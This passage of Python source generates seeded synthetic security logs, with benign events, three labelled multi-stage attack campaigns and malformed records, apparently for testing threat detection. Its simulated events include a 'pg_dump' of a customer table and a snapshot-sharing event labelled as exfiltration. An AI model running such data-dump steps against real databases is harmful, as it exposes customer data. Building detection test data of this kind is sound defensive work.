            "pg_dump --table=customers prod_db"
            if not stealth
            else "select customer_id, email, tier from customers_snapshot limit 1950"
        ),
        "rows_returned": 12400 if not stealth else 1950,
        "bytes_out": 19200000 if not stealth else 3100000,
        "outcome": "success",
        "geo_country": geo_pool[4],
        "asn": asn_pool[4],
    }, "Exfiltration", "pg_dump_customers")

    t += step_gap(25, 45) if stealth else step_gap(2, 5)
    add("evt-c3-009", t, "cloud", {
        "eventName": "ModifySnapshotAttribute" if not stealth else "DescribeSnapshots",
        "eventCategory": "data_transfer",
        "userIdentity": {"userName": "svc_deploy@corp.local"},
        "sourceIPAddress": ip_pool[4],
        "host": "analytics-01.corp.local",
        "resourceArn": "rds://snapshot/prod-db-daily",
        "outcome": "success",
        "geo_country": geo_pool[4],
        "asn": asn_pool[4],
        "bytes_out": 58200000 if not stealth else 10400000,
    }, "Exfiltration", "snapshot_exfil")

    meta = {
        "campaign_id": cid,
        "name": "API Exploitation to Customer Snapshot Exfiltration",
        "primary_user": "user:svc_deploy",
        "primary_host": "host:api-gw-01.corp.local",
        "profile": "stealth" if stealth else "standard",
        "event_count": len(entries),
        "tactics": [
            "Initial Access",
            "Execution",
            "Privilege Escalation",
            "Lateral Movement",
            "Exfiltration",
        ],
    }
    return meta, entries


def _build_malformed_events(count: int, base_ts: datetime) -> list[dict[str, Any]]:
    malformed: list[dict[str, Any]] = []
    for i in range(count):
        if i % 3 == 0:
            malformed.append({"event_id": f"bad-{i+1}", "source": "unknown_src"})
        elif i % 3 == 1:
            malformed.append({"event_id": f"bad-{i+1}", "timestamp": "not-a-timestamp", "source": "idp"})
        else:
            malformed.append({"source": "cloud", "timestamp": format_iso_ts(base_ts)})
    return malformed


def generate_dataset(
    total_events: int = 10000,
    seed: int = 42,
    stealth: bool = False,
    malformed_count: int = 0,
    base_time: datetime | None = None,
) -> GeneratedDataset:
    """Generate a seeded multi-source dataset with 3 embedded multi-stage campaigns.

    Ground-truth labels are strictly separated into `CampaignManifest` and never
    attached to `raw_events`.
    """
    rng = random.Random(seed)
    start = base_time or datetime(2026, 12, 20, 6, 0, 0, tzinfo=timezone.utc)
    horizon_seconds = 18 * 3600 if stealth else 8 * 3600

    c1_meta, c1_entries = _campaign_1_cloud_pivot(start + timedelta(minutes=75), stealth, rng)
    c2_meta, c2_entries = _campaign_2_cred_stuff(start + timedelta(minutes=160), stealth, rng)
    c3_meta, c3_entries = _campaign_3_api_exploit(start + timedelta(minutes=245), stealth, rng)

    attack_entries = c1_entries + c2_entries + c3_entries
    attack_count = len(attack_entries)
    benign_count = max(0, total_events - attack_count)

    sources = ["idp", "cloud", "endpoint", "web", "database"]
    source_weights = [0.22, 0.22, 0.24, 0.18, 0.14]

    raw_events: list[dict[str, Any]] = []
    labels: dict[str, dict[str, Any]] = {}

    for i in range(benign_count):
        ev_id = f"evt-b-{i + 1:05d}"
        offset = rng.randint(0, horizon_seconds)
        ts = start + timedelta(seconds=offset)
        src = rng.choices(sources, weights=source_weights, k=1)[0]
        raw_events.append(_build_benign_event(rng, ev_id, ts, src))
        labels[ev_id] = asdict(GroundTruthEntry(event_id=ev_id, is_attack=False, profile="benign"))

    for ev, gt in attack_entries:
        raw_events.append(ev)
        labels[gt.event_id] = asdict(gt)

    malformed = _build_malformed_events(malformed_count, start)
    raw_events.extend(malformed)

    # Sort deterministically by timestamp (malformed records placed at end for determinism)
    raw_events.sort(
        key=lambda e: (
            0 if isinstance(e.get("timestamp"), str) and "T" in str(e.get("timestamp")) else 1,
            str(e.get("timestamp", "")),
            str(e.get("event_id", "")),
        )
    )

    manifest = CampaignManifest(
        seed=seed,
        profile="stealth" if stealth else "standard",
        total_events=len(raw_events),
        attack_event_count=attack_count,
        benign_event_count=benign_count,
        malformed_event_count=len(malformed),
        campaigns=[c1_meta, c2_meta, c3_meta],
        labels=labels,
    )
    return GeneratedDataset(raw_events=raw_events, manifest=manifest)


def write_dataset(dataset: GeneratedDataset, output_dir: Path, prefix: str = "seeded") -> tuple[Path, Path]:
    """Write raw events as JSONL and ground-truth labels as a separate manifest JSON."""
    output_dir.mkdir(parents=True, exist_ok=True)
    events_path = output_dir / f"{prefix}_events.jsonl"
    manifest_path = output_dir / f"{prefix}_manifest.json"

    with events_path.open("w", encoding="utf-8") as fh:
        for ev in dataset.raw_events:
            fh.write(json.dumps(ev) + "\n")

    with manifest_path.open("w", encoding="utf-8") as fh:
        json.dump(asdict(dataset.manifest), fh, indent=2)

    return events_path, manifest_path
